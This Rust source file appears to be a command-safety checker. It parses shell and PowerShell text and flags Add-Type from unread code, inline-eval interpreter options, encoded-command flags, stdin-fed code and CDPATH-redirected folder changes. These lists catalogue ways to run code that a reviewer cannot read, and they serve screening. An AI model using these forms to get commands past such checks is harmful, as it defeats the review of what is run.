const ADD_TYPE_LIBRARIES: &[&str] = &["assemblyname", "an"];

const ADD_TYPE_FLAGS: &[&str] = &["passthru", "ignorewarnings", "verbose", "debug"];

const FILE_TEXT_READERS: &[&str] = &["get-content", "gc", "cat", "type"];

fn names_an_assembly(option: &str) -> bool {
    let name = option_name(option)
        .and_then(|name| name.split(':').next())
        .unwrap_or_default();
    name.eq_ignore_ascii_case("an")
        || (!name.is_empty() && starts_with_ignoring_case("assemblyname", name))
}

struct TypeText<'t> {
    chars: &'t [char],
    at: usize,
}

impl<'t> TypeText<'t> {
    fn peek(&self) -> Option<char> {
        self.chars.get(self.at).copied()
    }

    fn skip_spaces(&mut self) {
        while self
            .peek()
            .is_some_and(|c| (c.is_whitespace() && c != '\n') || c == '`')
        {
            self.at += 1;
        }
    }

    fn starts_with(&self, word: &str) -> bool {
        word.chars().enumerate().all(|(step, c)| {
            self.chars
                .get(self.at + step)
                .is_some_and(|found| found.eq_ignore_ascii_case(&c))
        })
    }

    fn starts_a_literal(&self) -> bool {
        let quote = |at: usize| matches!(self.chars.get(at), Some('\'' | '"'));
        quote(self.at) || (self.peek() == Some('@') && quote(self.at + 1))
    }

    fn literal(&mut self) -> bool {
        let block = self.peek() == Some('@');
        self.at += usize::from(block);
        let quote = self.peek().unwrap_or_default();
        self.at += 1;
        let mut plain = true;
        while let Some(c) = self.peek() {
            self.at += 1;
            let next = self.peek();
            if c == quote {
                if block && next == Some('@') {
                    self.at += 1;
                    return plain;
                }
                if !block && next == Some(quote) {
                    self.at += 1;
                } else if !block {
                    return plain;
                }
            } else if quote == '"' && !block && matches!(c, '\\' | '`') {
                self.at += 1;
            } else if quote == '"' && c == '$' {
                plain &= !next.is_some_and(|n| identifier_char(n) || matches!(n, '(' | '{'));
            }
        }
        plain
    }

    fn ends_a_word(&self) -> bool {
        self.peek().is_none_or(|c| {
            c.is_whitespace() || matches!(c, ';' | '|' | '&' | ')' | '}' | ',' | '+')
        })
    }

    fn goes_on_after_a_list(&self) -> bool {
        !self.ends_a_word() || self.peek() == Some('+')
    }

    fn calls_a_quoted_name(&self, name: &str) -> bool {
        let quote = self.peek();
        let end = self.at + 1 + name.chars().count();
        let inside = TypeText {
            chars: self.chars,
            at: self.at + 1,
        };
        let called = self.chars[..self.at]
            .iter()
            .rev()
            .find(|c| !c.is_whitespace())
            .is_some_and(|c| matches!(c, '&' | '.'));
        called
            && inside.starts_with(name)
            && self.chars.get(end).copied() == quote
            && self.chars.get(end + 1).is_none_or(|c| c.is_whitespace())
    }

    fn follows_a_variable_and_equals(&self) -> bool {
        let before = &self.chars[..self.at];
        before.last() == Some(&'=')
            && before
                .iter()
                .rev()
                .take(LONGEST_GLUED_NAME)
                .take_while(|c| !(c.is_whitespace() || matches!(c, ';' | '|' | '&' | '"' | '\'')))
                .any(|c| *c == '$')
    }

    fn joined_literals(&mut self) -> bool {
        loop {
            if !self.starts_a_literal() || !self.literal() || !self.ends_a_word() {
                return false;
            }
            self.skip_spaces();
            if self.peek() != Some('+') {
                return !["*", "-f ", "-join", "-replace", "-creplace"]
                    .iter()
                    .any(|sign| self.starts_with(sign));
            }
            self.at += 1;
            while self.peek().is_some_and(char::is_whitespace) {
                self.at += 1;
            }
        }
    }

    fn group(&mut self) -> Option<&'t [char]> {
        let from = self.at + 1;
        let mut depth = 0usize;
        while let Some(c) = self.peek() {
            if self.starts_a_literal() {
                self.literal();
                continue;
            }
            self.at += 1;
            match c {
                '(' => depth += 1,
                ')' => depth = depth.saturating_sub(1),
                _ => {}
            }
            if depth == 0 {
                return self.chars.get(from..self.at - 1);
            }
        }
        None
    }

    fn word(&mut self) -> String {
        let from = self.at;
        while self
            .peek()
            .is_some_and(|c| !(c.is_whitespace() || matches!(c, ';' | '|' | ')' | '}' | '"' | ',')))
        {
            self.at += 1;
        }
        self.at = self.at.max(from + 1).min(self.chars.len());
        self.chars[from..self.at].iter().collect()
    }
}

fn reads_one_named_file(command: &str) -> bool {
    let lower = command.trim().to_ascii_lowercase();
    let read = lower
        .strip_suffix("out-string")
        .and_then(|rest| rest.trim_end().strip_suffix('|'))
        .unwrap_or(&lower);
    let mut words = read.split_whitespace();
    words
        .next()
        .is_some_and(|reader| FILE_TEXT_READERS.contains(&reader))
        && words.any(|word| !word.starts_with('-'))
        && !holds_any(
            read,
            &[
                '(', ')', '|', ';', '&', '{', '}', '*', '?', '[', ']', '@', '`', '<', '>', '%',
            ],
        )
        && !read
            .split_whitespace()
            .any(|word| has_unknown_variable(word.trim_matches(['"', '\''])))
}

fn reads_as_written_code(source: &[char]) -> bool {
    let mut text = TypeText {
        chars: source,
        at: 0,
    };
    while text.peek().is_some_and(char::is_whitespace) {
        text.at += 1;
    }
    if text.starts_a_literal() {
        return text.joined_literals() && text.peek().is_none();
    }
    reads_one_named_file(&source.iter().collect::<String>())
}

fn lists_plain_names(list: &[char]) -> bool {
    let mut text = TypeText { chars: list, at: 0 };
    loop {
        while text.peek().is_some_and(|c| c.is_whitespace() || c == ',') {
            text.at += 1;
        }
        if text.peek().is_none() {
            return true;
        }
        let from = text.at;
        if !matches!(text.peek(), Some('\'' | '"')) || !text.literal() || !text.ends_a_word() {
            return false;
        }
        let name = &list[from..text.at.min(list.len())];
        if name
            .iter()
            .any(|c| matches!(c, '/' | '\\' | ':' | '`') || PATTERN_SIGNS.contains(c))
        {
            return false;
        }
    }
}

fn holds_written_code(name: &str, chars: &[char]) -> bool {
    let mut assigned = false;
    let mut found = 0;
    for (at, _) in chars.iter().enumerate().filter(|(_, c)| **c == '$') {
        let mut text = TypeText { chars, at };
        let ends_here = chars
            .get(at + name.len())
            .is_none_or(|c| !identifier_char(*c));
        if !text.starts_with(name) || !ends_here {
            continue;
        }
        found += 1;
        if found > MAX_TYPE_VARIABLES {
            return false;
        }
        text.at += name.len();
        text.skip_spaces();
        if text.starts_with("+=") || text.starts_with("in ") {
            return false;
        }
        if text.peek() != Some('=') {
            continue;
        }
        text.at += 1;
        while text.peek().is_some_and(char::is_whitespace) {
            text.at += 1;
        }
        let from = text.at;
        let read = if text.starts_a_literal() {
            text.joined_literals()
        } else {
            while text.peek().is_some_and(|c| !matches!(c, ';' | '\n')) {
                text.at += 1;
            }
            reads_one_named_file(&chars[from..text.at].iter().collect::<String>())
        };
        if !read {
            return false;
        }
        assigned = true;
    }
    assigned
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum TypeSource {
    Code,
    File,
    Library,
    Other,
}

fn type_source_named(option: &str) -> TypeSource {
    let named = |known: &[&str]| {
        known
            .iter()
            .any(|known| starts_with_ignoring_case(known, option))
    };
    if named(ADD_TYPE_CODE) {
        TypeSource::Code
    } else if named(ADD_TYPE_FILES) {
        TypeSource::File
    } else if named(ADD_TYPE_LIBRARIES) {
        TypeSource::Library
    } else {
        TypeSource::Other
    }
}

fn type_source_unread(
    text: &mut TypeText,
    all: &[char],
    source: TypeSource,
    separated: bool,
) -> bool {
    match text.peek() {
        _ if text.starts_a_literal() => {
            let from = text.at;
            if !text.literal() || !text.ends_a_word() {
                return true;
            }
            matches!(source, TypeSource::File | TypeSource::Library)
                && all[from..text.at.min(all.len())]
                    .iter()
                    .any(|c| PATTERN_SIGNS.contains(c))
        }
        Some('@') if source == TypeSource::Library && all.get(text.at + 1) == Some(&'(') => {
            text.at += 1;
            !text.group().is_some_and(lists_plain_names) || text.goes_on_after_a_list()
        }
        Some('(') => {
            let group = text.group().unwrap_or_default();
            !(reads_as_written_code(group)
                || (source == TypeSource::Library
                    && lists_plain_names(group)
                    && !group.is_empty()
                    && !text.goes_on_after_a_list()))
        }
        Some('$') => {
            let name = text.word();
            if name.contains(['/', '\\']) {
                return has_unknown_variable(&name);
            }
            !(separated
                || (source == TypeSource::Code
                    && name.len() > 1
                    && name[1..].chars().all(identifier_char)
                    && holds_written_code(&name, all)))
        }
        Some('@' | '[') => true,
        _ => {
            let word = text.word();
            word.contains(PATTERN_SIGNS) || word.contains("$(") || has_unknown_variable(&word)
        }
    }
}

fn add_type_unread(text: &mut TypeText, all: &[char], separated: bool) -> bool {
    let mut expected = TypeSource::Code;
    loop {
        text.skip_spaces();
        let next = all.get(text.at + 1);
        let c = match text.peek() {
            None | Some(';' | '|' | '&' | ')' | '}' | '\n') => return false,
            Some(c) => c,
        };
        if c == '-' && next.is_some_and(char::is_ascii_alphabetic) {
            let from = text.at + 1;
            text.at = from;
            while text.peek().is_some_and(identifier_char) {
                text.at += 1;
            }
            let name: String = all[from..text.at].iter().collect();
            expected = type_source_named(&name);
            if expected == TypeSource::Other
                && ADD_TYPE_FLAGS
                    .iter()
                    .any(|known| starts_with_ignoring_case(known, &name))
            {
                expected = TypeSource::Code;
            }
            text.at += usize::from(text.peek() == Some(':'));
            continue;
        }
        if expected != TypeSource::Other {
            if type_source_unread(text, all, expected, separated) {
                return true;
            }
        } else if text.starts_a_literal() {
            text.literal();
        } else if c == '(' || (c == '@' && next == Some(&'(')) {
            text.at += usize::from(c == '@');
            text.group();
        } else {
            text.word();
        }
        text.skip_spaces();
        if text.peek() == Some(',') {
            text.at += 1;
            while text.peek().is_some_and(char::is_whitespace) {
                text.at += 1;
            }
        } else if expected != TypeSource::Other {
            return false;
        } else {
            expected = TypeSource::Code;
        }
    }
}

fn without_word_ticks(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '`' {
            out.push(c);
            continue;
        }
        match chars.peek() {
            Some(next) if next.is_ascii_alphabetic() || *next == '-' => {}
            Some('\r' | '\n') => {
                chars.next_if_eq(&'\r');
                chars.next_if_eq(&'\n');
                out.push(' ');
            }
            _ => out.push(c),
        }
    }
    out
}

fn adds_a_type_from_unread_code(text: &str, separated: bool) -> bool {
    let named = without_quoting(text).matches(ADD_TYPE).count();
    if named == 0 {
        return false;
    }
    let text = without_word_ticks(text);
    if named > MAX_ADD_TYPES || named > text.to_ascii_lowercase().matches(ADD_TYPE).count() {
        return true;
    }
    let chars: Vec<char> = text.chars().collect();
    let mut scan = TypeText {
        chars: &chars,
        at: 0,
    };
    while let Some(c) = scan.peek() {
        let quoted_name = scan.starts_a_literal() && scan.calls_a_quoted_name(ADD_TYPE);
        if scan.starts_a_literal() && !quoted_name {
            scan.literal();
            continue;
        }
        if c == '\\' && matches!(chars.get(scan.at + 1), Some('"' | '\'')) {
            scan.at += 2;
            continue;
        }
        let starts = scan.at == 0
            || chars[scan.at - 1].is_whitespace()
            || matches!(chars[scan.at - 1], ';' | '|' | '&' | '(' | '{' | '\\' | '!')
            || scan.follows_a_variable_and_equals();
        let end = scan.at + ADD_TYPE.len();
        let plain_name = starts
            && scan.starts_with(ADD_TYPE)
            && chars.get(end).is_none_or(|c| c.is_whitespace());
        if quoted_name || plain_name {
            scan.at = if quoted_name { end + 2 } else { end };
            if add_type_unread(&mut scan, &chars, separated) {
                return true;
            }
            continue;
        }
        scan.at += 1;
    }
    false
}

fn calls_a_computed_command(text: &str) -> bool {
    let chars: Vec<char> = text.chars().collect();
    chars.iter().enumerate().any(|(at, &c)| {
        let operator = match c {
            '&' => chars.get(at + 1) != Some(&'&') && (at == 0 || chars[at - 1] != '&'),
            '.' => at == 0 || chars[at - 1].is_whitespace() || ";|{(\"'".contains(chars[at - 1]),
            _ => false,
        };
        operator
            && chars[at + 1..]
                .iter()
                .find(|next| !next.is_whitespace())
                .is_some_and(|&next| next == '(')
    })
}

fn names_powershell(lower_text: &str) -> bool {
    lower_text.contains("pwsh") || lower_text.contains("powershell")
}

fn short_flags_with(word: &str, letters: &[char]) -> bool {
    word.strip_prefix('-').is_some_and(|flags| {
        !flags.starts_with('-')
            && flags
                .chars()
                .take_while(char::is_ascii_alphabetic)
                .any(|c| letters.contains(&c))
    })
}

fn long_option_named(word: &str, names: &[&str]) -> bool {
    word.strip_prefix("--").is_some_and(|long| {
        let name = long.split('=').next().unwrap_or_default();
        names.contains(&name)
    })
}

fn inline_code_option(program: &str, word: &str) -> bool {
    match program {
        "python" | "pythonw" | "py" | "pyw" | "pypy" | "ipython" | "ptipython" | "xonsh" => {
            short_flags_with(word, &['c'])
        }
        "r" | "rterm" | "jrunscript" => word == "-e",
        "node" | "nodejs" | "bun" => {
            short_flags_with(word, &['e', 'p'])
                || long_option_named(word, &["eval", "print"])
                || word.contains("data:")
        }
        "julia" => {
            short_flags_with(word, &['e', 'E']) || long_option_named(word, &["eval", "print"])
        }
        "ruby" | "lua" | "luajit" | "rscript" | "osascript" | "groovy" => {
            short_flags_with(word, &['e'])
        }
        "perl" => short_flags_with(word, &['e', 'E', 'M', 'm']),
        "php" => short_flags_with(word, &['r', 'R', 'B', 'E']),
        "deno" => word == "eval" || word.contains("data:"),
        "awk" | "gawk" | "mawk" | "nawk" => {
            word.contains("system") || word.contains('|') || word.contains("getline")
        }
        "find" => matches!(word, "-exec" | "-execdir" | "-ok" | "-okdir"),
        "script" => short_flags_with(word, &['c']) || long_option_named(word, &["command"]),
        _ => false,
    }
}

const POWERSHELL_FLAGS: &[&str] = &[
    "noprofile",
    "nologo",
    "noninteractive",
    "noexit",
    "sta",
    "mta",
];

const POWERSHELL_VALUE_OPTIONS: &[&str] = &[
    "executionpolicy",
    "inputformat",
    "outputformat",
    "windowstyle",
    "configurationname",
    "workingdirectory",
    "ep",
    "if",
    "of",
    "wd",
    "config",
];

enum PowerShellWord {
    Script,
    Flag,
    Value { glued: bool },
    Unknown,
    NotAnOption,
}

fn powershell_word(token: &str) -> PowerShellWord {
    let slash_option = token.strip_prefix('/').is_some_and(|rest| {
        let name = rest.split([':', '=']).next().unwrap_or_default();
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphabetic())
    });
    if !(slash_option || (token.len() > 1 && token.starts_with('-'))) {
        return PowerShellWord::NotAnOption;
    }
    if powershell_script_option(token).is_some() || encoded_powershell_option(token) {
        return PowerShellWord::Script;
    }
    let Some(spelled) = option_name(token) else {
        return PowerShellWord::Unknown;
    };
    let (name, glued) = match spelled.split_once([':', '=']) {
        Some((name, value)) => (name, !value.is_empty()),
        None => (spelled, false),
    };
    let name = name.to_ascii_lowercase();
    if name.is_empty() {
        PowerShellWord::Unknown
    } else if POWERSHELL_FLAGS.iter().any(|flag| flag.starts_with(&name)) {
        PowerShellWord::Flag
    } else if POWERSHELL_VALUE_OPTIONS
        .iter()
        .any(|option| option.starts_with(&name))
    {
        PowerShellWord::Value { glued }
    } else {
        PowerShellWord::Unknown
    }
}

const UNREADABLE_INPUT_CODE: &str = "runs code that a program reads from its input";

const UNREADABLE_CDPATH_FOLDER: &str =
    "changes into a relative folder while CDPATH is set, so cd may go elsewhere";

const INPUT_CODE_PROGRAMS: &[&str] = &[
    "python",
    "pythonw",
    "py",
    "pyw",
    "pypy",
    "node",
    "nodejs",
    "bun",
    "deno",
    "ruby",
    "irb",
    "perl",
    "php",
    "lua",
    "luajit",
    "julia",
    "rscript",
    "osascript",
    "groovy",
    "tclsh",
    "wish",
    "pwsh",
    "powershell",
    "powershell_ise",
    "ipython",
    "ptipython",
    "bpython",
    "ptpython",
    "r",
    "rterm",
    "groovysh",
    "jshell",
    "jrunscript",
    "php-cgi",
    "xonsh",
    "jupyter",
    "jupyter-console",
    "jupyter-run",
];

const INPUT_NAMES: &[&str] = &[
    "-",
    "/dev/stdin",
    "/dev/fd/0",
    "/proc/self/fd/0",
    "con",
    "con:",
    "conin$",
];

const CDPATH_FOLDER_CHANGERS: &[&str] = &["cd", "pushd", "chdir"];

fn cdpath_set_from(var: impl Fn(&str) -> Option<std::ffi::OsString>) -> bool {
    var("CDPATH").is_some_and(|value| !value.is_empty())
}

fn cdpath_may_lead_elsewhere(folder: &str) -> bool {
    let dot_led = ["./", "../", ".\\", "..\\"]
        .iter()
        .any(|start| folder.starts_with(start));
    let drive = folder.len() > 1 && folder.as_bytes()[1] == b':';
    !(folder.is_empty()
        || folder == "."
        || folder == ".."
        || dot_led
        || drive
        || folder.starts_with(['/', '\\', '~', '$', '%']))
}

struct InputCodeRules {
    flag_letters: &'static str,
    value_letters: &'static str,
    glued_letters: &'static str,
    input_letters: &'static str,
    code_letters: &'static str,
    flag_words: &'static [&'static str],
    flag_prefixes: &'static [&'static str],
    value_words: &'static [&'static str],
    input_words: &'static [&'static str],
    code_prefixes: &'static [&'static str],
    info_words: &'static [&'static str],
    rejects_unknown_letters: bool,
}

const COMMON_INFO_WORDS: &[&str] = &["--version", "-v", "-V", "--help", "-h", "-?"];

const NO_INPUT_CODE_RULES: InputCodeRules = InputCodeRules {
    flag_letters: "",
    value_letters: "",
    glued_letters: "",
    input_letters: "",
    code_letters: "",
    flag_words: &[],
    flag_prefixes: &[],
    value_words: &[],
    input_words: &[],
    code_prefixes: &[],
    info_words: COMMON_INFO_WORDS,
    rejects_unknown_letters: false,
};

fn input_code_rules(program: &str) -> InputCodeRules {
    match program {
        "python" | "pythonw" | "py" | "pyw" | "pypy" => InputCodeRules {
            flag_letters: "bBdEhIOPqRsSuvVx?",
            value_letters: "WX",
            input_letters: "i",
            code_letters: "m",
            rejects_unknown_letters: true,
            flag_words: &["--", "--help-env", "--help-xoptions", "--help-all"],
            info_words: &[
                "--version",
                "-V",
                "--help",
                "-h",
                "-?",
                "-0",
                "-0p",
                "--list",
                "--list-paths",
            ],
            ..NO_INPUT_CODE_RULES
        },
        "node" | "nodejs" | "bun" => InputCodeRules {
            flag_letters: "vhc",
            value_letters: "rC",
            input_letters: "i",
            rejects_unknown_letters: true,
            flag_words: &[
                "--",
                "--check",
                "--watch",
                "--test",
                "--expose-gc",
                "--prof",
                "--jitless",
                "--hot",
                "--smol",
                "--bun",
                "--silent",
                "--frozen-intrinsics",
                "--pending-deprecation",
                "--throw-deprecation",
                "--abort-on-uncaught-exception",
                "--preserve-symlinks",
                "--preserve-symlinks-main",
            ],
            flag_prefixes: &[
                "--no-",
                "--trace-",
                "--inspect",
                "--enable-",
                "--experimental-",
                "--harmony",
                "--allow-",
            ],
            value_words: &[
                "--experimental-loader",
                "--experimental-policy",
                "--experimental-config-file",
                "--inspect-port",
                "--trace-event-categories",
                "--trace-event-file-pattern",
            ],
            input_words: &["--interactive"],
            info_words: &["--version", "-v", "--help", "-h"],
            ..NO_INPUT_CODE_RULES
        },
        "deno" => InputCodeRules {
            info_words: &["--version", "-V", "--help", "-h"],
            flag_letters: "AqrVh",
            value_letters: "cL",
            flag_words: &["--", "--quiet", "--reload", "--watch", "--check"],
            flag_prefixes: &["--allow-", "--deny-", "--unstable", "--no-"],
            ..NO_INPUT_CODE_RULES
        },
        "ruby" | "irb" => InputCodeRules {
            flag_letters: "wWvdcnpalsSUyhf",
            value_letters: "rICEFK",
            glued_letters: "xi0123456789",
            flag_words: &[
                "--",
                "--verbose",
                "--jit",
                "--yjit",
                "--disable-gems",
                "--copyright",
                "--noinspect",
                "--inspect",
                "--simple-prompt",
                "--noprompt",
            ],
            ..NO_INPUT_CODE_RULES
        },
        "perl" => InputCodeRules {
            flag_letters: "wWXTtnpalsUScuvVh",
            value_letters: "I",
            glued_letters: "xi0123456789lCFD",
            input_letters: "d",
            flag_words: &["--"],
            ..NO_INPUT_CODE_RULES
        },
        "php" | "php-cgi" => InputCodeRules {
            flag_letters: "nqHswvhlemi",
            value_letters: "cdztS",
            input_letters: "a",
            code_letters: "fF",
            flag_words: &["--"],
            input_words: &["--interactive"],
            info_words: &[
                "--version",
                "-v",
                "--help",
                "-h",
                "-i",
                "--info",
                "-m",
                "--modules",
            ],
            ..NO_INPUT_CODE_RULES
        },
        "lua" | "luajit" => InputCodeRules {
            flag_letters: "vEWb",
            value_letters: "lj",
            glued_letters: "O",
            input_letters: "i",
            flag_words: &["--"],
            ..NO_INPUT_CODE_RULES
        },
        "julia" => InputCodeRules {
            flag_letters: "qvh",
            value_letters: "tpJCLH",
            glued_letters: "Og",
            input_letters: "i",
            flag_words: &["--", "--quiet", "--banner"],
            input_words: &["--interactive"],
            ..NO_INPUT_CODE_RULES
        },
        "rscript" => InputCodeRules {
            flag_words: &[
                "--",
                "--vanilla",
                "--verbose",
                "--slave",
                "--quiet",
                "--silent",
                "--restore",
                "--save",
            ],
            flag_prefixes: &["--no-"],
            code_prefixes: &["--file="],
            info_words: &["--version", "--help"],
            ..NO_INPUT_CODE_RULES
        },
        "osascript" => InputCodeRules {
            value_letters: "ls",
            input_letters: "i",
            info_words: &[],
            ..NO_INPUT_CODE_RULES
        },
        "ipython" | "ptipython" | "bpython" | "ptpython" => InputCodeRules {
            flag_letters: "qVh",
            input_letters: "i",
            code_letters: "m",
            flag_words: &["--"],
            flag_prefixes: &[
                "--no-",
                "--simple",
                "--quick",
                "--quiet",
                "--classic",
                "--pylab",
                "--vi",
                "--light-bg",
                "--dark-bg",
            ],
            info_words: &["--version", "--help", "-h"],
            ..NO_INPUT_CODE_RULES
        },
        "r" | "rterm" => InputCodeRules {
            flag_letters: "qs",
            code_letters: "f",
            code_prefixes: &["--file="],
            flag_words: &[
                "--",
                "--vanilla",
                "--save",
                "--restore",
                "--slave",
                "--silent",
                "--quiet",
                "--verbose",
                "--ess",
            ],
            flag_prefixes: &["--no-"],
            input_words: &["--interactive"],
            info_words: &["--version", "--help", "-h"],
            ..NO_INPUT_CODE_RULES
        },
        "jrunscript" => InputCodeRules {
            glued_letters: "JD",
            code_letters: "f",
            value_words: &["-cp", "-classpath", "-encoding", "-l"],
            info_words: &["-help", "--help", "-?", "-h", "-q"],
            ..NO_INPUT_CODE_RULES
        },
        "xonsh" => InputCodeRules {
            flag_letters: "l",
            value_letters: "D",
            input_letters: "i",
            flag_words: &["--", "--login", "--no-rc", "--no-env"],
            input_words: &["--interactive"],
            info_words: &["--version", "-V", "--help", "-h"],
            ..NO_INPUT_CODE_RULES
        },
        "groovysh" | "jshell" => InputCodeRules {
            info_words: &["--version", "--help", "-h"],
            ..NO_INPUT_CODE_RULES
        },
        "tclsh" | "wish" => InputCodeRules {
            value_words: &["-encoding"],
            info_words: &[],
            ..NO_INPUT_CODE_RULES
        },
        "groovy" => InputCodeRules {
            info_words: &["--version", "-v", "--help", "-h"],
            flag_letters: "npdhv",
            value_letters: "aD",
            value_words: &["-cp", "-classpath", "--classpath", "--encoding", "-l"],
            flag_words: &["--"],
            ..NO_INPUT_CODE_RULES
        },
        _ => InputCodeRules {
            value_words: &["-encoding"],
            ..NO_INPUT_CODE_RULES
        },
    }
}

enum InputOption {
    Flag,
    Value,
    CodeHere,
    CodeNext,
    ReadsInput,
}

fn short_input_option(rules: &InputCodeRules, letters: &str) -> InputOption {
    for (at, c) in letters.char_indices() {
        let glued = !letters[at + c.len_utf8()..].is_empty();
        if matches!(c, ':' | '=' | '.') || rules.glued_letters.contains(c) {
            return InputOption::Flag;
        }
        if rules.input_letters.contains(c) {
            return InputOption::ReadsInput;
        }
        if rules.code_letters.contains(c) {
            return if glued {
                InputOption::CodeHere
            } else {
                InputOption::CodeNext
            };
        }
        if rules.value_letters.contains(c) {
            return if glued {
                InputOption::Flag
            } else {
                InputOption::Value
            };
        }
        if !(c.is_ascii_digit() || rules.flag_letters.contains(c) || rules.rejects_unknown_letters)
        {
            return InputOption::Value;
        }
    }
    InputOption::Flag
}

fn input_option(program: &str, word: &str) -> InputOption {
    let rules = input_code_rules(program);
    let lower = word.to_ascii_lowercase();
    if rules.input_words.contains(&lower.as_str()) {
        return InputOption::ReadsInput;
    }
    if rules
        .code_prefixes
        .iter()
        .any(|start| lower.starts_with(start))
    {
        return InputOption::CodeHere;
    }
    if rules.value_words.contains(&word) || rules.value_words.contains(&lower.as_str()) {
        return InputOption::Value;
    }
    if rules.info_words.contains(&word)
        || rules.flag_words.contains(&lower.as_str())
        || COMMON_INFO_WORDS.contains(&lower.as_str())
    {
        return InputOption::Flag;
    }
    match word.strip_prefix("--") {
        Some(long) if long.contains('=') => InputOption::Flag,
        Some(_)
            if rules
                .flag_prefixes
                .iter()
                .any(|start| lower.starts_with(start)) =>
        {
            InputOption::Flag
        }
        Some(_) => InputOption::Value,
        None => short_input_option(&rules, &word[1..]),
    }
}

fn powershell_input_option(word: &str) -> Option<InputOption> {
    match powershell_word(word) {
        PowerShellWord::Script => Some(match powershell_script_option(word) {
            Some(Some(glued)) if INPUT_NAMES.contains(&glued.to_ascii_lowercase().as_str()) => {
                InputOption::ReadsInput
            }
            Some(None) => InputOption::CodeNext,
            _ => InputOption::CodeHere,
        }),
        PowerShellWord::Value { glued: false } | PowerShellWord::Unknown => {
            Some(InputOption::Value)
        }
        PowerShellWord::Value { glued: true } | PowerShellWord::Flag => Some(InputOption::Flag),
        PowerShellWord::NotAnOption => None,
    }
}

#[derive(Default)]
struct InputCode {
    program: String,
    code_named: bool,
    reads_input: bool,
    asks_info: bool,
    asks_more: bool,
    stops_with_an_error: bool,
    value_next: bool,
    code_next: bool,
    subcommand_open: bool,
    module_runner: bool,
    jupyter: bool,
}

impl InputCode {
    fn start(program: &str) -> Self {
        InputCode {
            program: program.to_owned(),
            code_named: program == "jupyter",
            jupyter: program == "jupyter",
            subcommand_open: matches!(program, "deno" | "bun"),
            ..InputCode::default()
        }
    }

    fn takes_code_from_input(&self) -> bool {
        let only_shows_info = self.asks_info && !self.asks_more;
        !self.program.is_empty() && (self.reads_input || (!self.code_named && !only_shows_info))
    }

    fn read_word(&mut self, text: &str) {
        if self.program.is_empty() || self.reads_input {
            return;
        }
        let powershell = POWERSHELL_NAMES.contains(&self.program.as_str());
        self.stops_with_an_error |= powershell && stops_powershell_with_an_error(text);
        if powershell && !self.stops_with_an_error && keeps_powershell_open(text, self.code_named) {
            self.reads_input = true;
            return;
        }
        if self.code_named {
            let module = text
                .strip_prefix("--module=")
                .or_else(|| text.strip_prefix("-m"))
                .unwrap_or(text);
            self.reads_input |=
                self.module_runner && (is_input_name(text) || python_module_reads_input(module));
            self.reads_input |= self.jupyter && matches!(text, "console" | "run");
            self.reads_input |=
                matches!(self.program.as_str(), "r" | "rterm") && text == "--interactive";
            return;
        }
        let lower = text.to_ascii_lowercase();
        let unknowable = has_closed_substitution(text) || has_unknown_variable(text);
        if INPUT_NAMES.contains(&lower.as_str()) || unknowable {
            self.reads_input = true;
            return;
        }
        if std::mem::take(&mut self.code_next) {
            self.name_code(text);
            return;
        }
        if std::mem::take(&mut self.value_next) {
            return;
        }
        let option = if powershell {
            powershell_input_option(text)
        } else {
            (text.len() > 1 && text.starts_with('-')).then(|| input_option(&self.program, text))
        };
        let Some(option) = option else {
            self.asks_more = true;
            self.read_positional(&lower);
            return;
        };
        if !powershell && input_code_rules(&self.program).info_words.contains(&text) {
            self.asks_info = true;
        } else if !picks_a_python_version(&self.program, text) {
            self.asks_more = true;
        }
        match option {
            InputOption::Flag => {}
            InputOption::Value => self.value_next = true,
            InputOption::CodeHere if powershell => self.code_named = true,
            InputOption::CodeHere => self.name_code(code_in_option(&self.program, text)),
            InputOption::CodeNext => self.code_next = true,
            InputOption::ReadsInput => self.reads_input = true,
        }
    }

    fn name_code(&mut self, code: &str) {
        let python = PYTHON_PROMPTS.contains(&self.program.as_str());
        let reads = is_input_name(code) || (python && python_module_reads_input(code));
        self.module_runner = python && names_a_package(code, PYTHON_MODULE_RUNNERS);
        self.jupyter = python && names_a_package(code, &["jupyter", "jupyter_core"]);
        self.reads_input |= reads;
        self.code_named = !reads;
    }

    fn read_positional(&mut self, lower: &str) {
        let subcommand = std::mem::take(&mut self.subcommand_open);
        self.code_named = match self.program.as_str() {
            "groovysh" | "jshell" => false,
            "r" | "rterm" => matches!(lower, "cmd" | "rhome"),
            _ => !(subcommand && matches!(lower, "run" | "repl")),
        };
    }
}

const PYTHON_PROMPTS: &[&str] = &[
    "python",
    "pythonw",
    "py",
    "pyw",
    "pypy",
    "ipython",
    "ptipython",
];

const PYTHON_INPUT_MODULES: &[&str] = &[
    "code",
    "asyncio",
    "ipython",
    "idlelib",
    "ptpython",
    "ptipython",
    "bpython",
    "pdb",
    "ipdb",
    "bpdb",
    "pudb",
    "xonsh",
    "timeit",
    "_pyrepl",
    "jupyter_console",
];

const PYTHON_MODULE_RUNNERS: &[&str] = &["cprofile", "profile", "trace", "runpy", "coverage"];

fn names_a_package(module: &str, known: &[&str]) -> bool {
    let package = module.split('.').next().unwrap_or_default().trim();
    known.iter().any(|name| name.eq_ignore_ascii_case(package))
}

fn python_module_reads_input(module: &str) -> bool {
    names_a_package(module, PYTHON_INPUT_MODULES)
}

fn code_in_option<'t>(program: &str, word: &'t str) -> &'t str {
    if word.starts_with("--") {
        return word.split_once('=').map_or("", |(_, value)| value);
    }
    word.find(|c| input_code_rules(program).code_letters.contains(c))
        .map_or("", |at| &word[at + 1..])
}

fn picks_a_python_version(program: &str, word: &str) -> bool {
    matches!(program, "py" | "pyw")
        && word.strip_prefix('-').is_some_and(|rest| {
            rest.starts_with(|c: char| c.is_ascii_digit()) || rest.starts_with("V:")
        })
}

fn stops_powershell_with_an_error(word: &str) -> bool {
    word.split_once(':').is_some_and(|(name, value)| {
        name.eq_ignore_ascii_case("-executionpolicy")
            && !value.is_empty()
            && value.chars().all(|c| c.is_ascii_alphabetic())
    })
}

fn keeps_powershell_open(word: &str, code_named: bool) -> bool {
    option_name(word).is_some_and(|spelled| {
        let name = spelled.split([':', '=']).next().unwrap_or_default();
        !name.is_empty()
            && (name.len() >= "noe".len() || !code_named)
            && starts_with_ignoring_case("noexit", name)
    })
}

const VERSIONED_PROGRAMS: &[&str] = &[
    "ipython", "pythonw", "python", "pypy", "luajit", "lua", "ruby", "irb", "node", "perl",
    "php-cgi", "php", "julia", "tclsh", "wish", "groovy",
];

const PYTHON_BUILD_TAILS: &[&str] = &["_d", "d", "t", "dbg", "-dbg"];

const LONGEST_VERSION_TAIL: usize = 5;

